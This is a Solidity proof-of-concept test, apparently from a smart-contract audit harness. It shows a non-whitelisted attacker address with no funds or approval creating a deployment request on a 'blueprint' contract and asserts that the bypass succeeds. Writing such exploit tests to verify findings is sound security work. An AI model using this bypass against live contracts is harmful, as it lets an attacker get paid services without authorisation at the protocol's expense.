// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_298_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        _attacker(attacker);
        _victim(address(0xBEEF));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Pre-check: attacker has no funds, no approval, no whitelist status
        assertEq(mockToken.balanceOf(attacker), 0, "attacker has balance");
        assertEq(mockToken.allowance(attacker, address(blueprint)), 0, "attacker has approval");
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker whitelisted");

        // Attempt the claimed free deployment request
        bytes32 pid = keccak256("attacker-free-project");
        bytes memory data = abi.encodeWithSelector(
            blueprint.createProjectIDAndDeploymentRequest.selector,
            pid,
            "base64ProposalData",
            "https://server.example"
        );
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: a deployment request exists for the attacker
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != bytes32(0), "no deployment request created");
    }
}
